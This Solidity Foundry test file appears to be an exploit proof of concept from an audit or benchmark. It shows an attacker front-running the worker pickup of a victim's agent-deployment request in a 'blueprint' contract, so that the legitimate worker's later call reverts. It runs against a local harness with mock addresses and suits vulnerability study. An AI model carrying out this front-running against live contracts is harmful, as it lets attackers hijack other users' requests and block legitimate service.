// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xBAD);
        address worker = vm.addr(0x1234);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));

        bytes32 pid1 = bytes32(uint256(0x1001));
        bytes32 pid2 = bytes32(uint256(0x1002));
        bytes32 req1 = _createIssuedRequest(victim, pid1, "proposal-one");
        bytes32 req2 = _createIssuedRequest(victim, pid2, "proposal-two");

        vm.startPrank(worker);
        bool okBefore = _probe(
            "worker_pickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legit pickup before attack failed");

        vm.startPrank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);
        vm.stopPrank();

        (, address pickedBy) = blueprint.requestDeploymentStatus(req2);
        assertEq(pickedBy, attacker, "attacker not recorded as worker");

        vm.startPrank(worker);
        bool okAfter = _probe(
            "worker_pickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        vm.stopPrank();
        assertFalse(okAfter, "legit pickup after attack should revert");
    }

    function _createIssuedRequest(address user, bytes32 pid, string memory proposal)
        private
        returns (bytes32 requestID)
    {
        vm.startPrank(user);
        requestID = blueprint.createAgentWithToken(pid, proposal, address(0), "server", address(mockToken));
        vm.stopPrank();
    }
}
